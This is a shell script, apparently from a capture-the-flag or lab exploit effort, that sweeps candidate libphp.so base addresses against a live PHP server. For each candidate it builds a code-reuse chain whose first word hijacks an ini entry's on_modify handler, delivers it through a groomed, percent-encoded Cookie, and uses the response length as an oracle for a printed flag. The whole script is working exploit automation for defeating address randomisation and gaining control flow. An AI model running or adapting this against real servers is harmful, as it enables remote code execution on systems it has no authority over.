#!/bin/sh
# Sweep the libphp base over the whole 32 MiB brk range with the documented live shape.
#
# The chain's first word is the address PHP calls as the ini entry's on_modify handler, so the
# only free variable is where libphp.so landed. The oracle is the response length: the counter
# page is 3431 bytes, and our chain ends in php_printf, so a printed flag makes the body longer.
# Percent-encoding (-ckurl) keeps the decoded value at -cklen bytes while the wire bytes stay in
# the set Apache accepts in a Cookie.
#
# usage: LIVE=<host:port> START=<first candidate> COUNT=<n> TAG=<name> sh tmp/basesweep.sh
set -u
cd . || exit 1
STEP="${STEP:-4096}"
START="${START:-0}"
COUNT="${COUNT:-1024}"
TAG="${TAG:-base}"
LIVE="${LIVE:?}"
OUT=tmp/lab/base-$TAG.log
: > "$OUT"
i="$START"
end=$((START + COUNT))
while [ "$i" -lt "$end" ]; do
    b=$(printf '0x%x' $((0x7ffff3a00000 + i * STEP)))
    ck=$(bin/chainbuild -stage leak -base "$b" -heap 0x555555800000 -text-off 32 -fd 3 \
        -out-hex "tmp/lab/sweep-hex-$TAG.txt" >/dev/null 2>&1; cat "tmp/lab/sweep-hex-$TAG.txt" | tr -d '\n\r ')
    res=$(bin/labfuzz -host "$LIVE" -tls -chunked -mode mix -cmode progress -size 1048576 \
        -timeout 40s -repeat 1 -cklen 24 -ckgroom 26 -ckurl -ckseq "$ck" 2>&1 | tr '\n' ' ')
    sig=$(echo "$res" | awk '{for(i=1;i<=NF;i++) if($i ~ /^[0-9]{3}$/ && $(i+1) ~ /^[0-9]+$/) printf "%s/%s ",$i,$(i+1)}')
    if [ "$sig" != "200/3431 200/3431 200/3431 200/3431 " ]; then
        echo "HIT i=$i base=$b sig=[$sig] $res" | tee -a "$OUT"
    else
        echo "ok i=$i base=$b" >> "$OUT"
    fi
    i=$((i + 1))
done
echo "BASEDONE tag=$TAG start=$START count=$COUNT" | tee -a "$OUT"
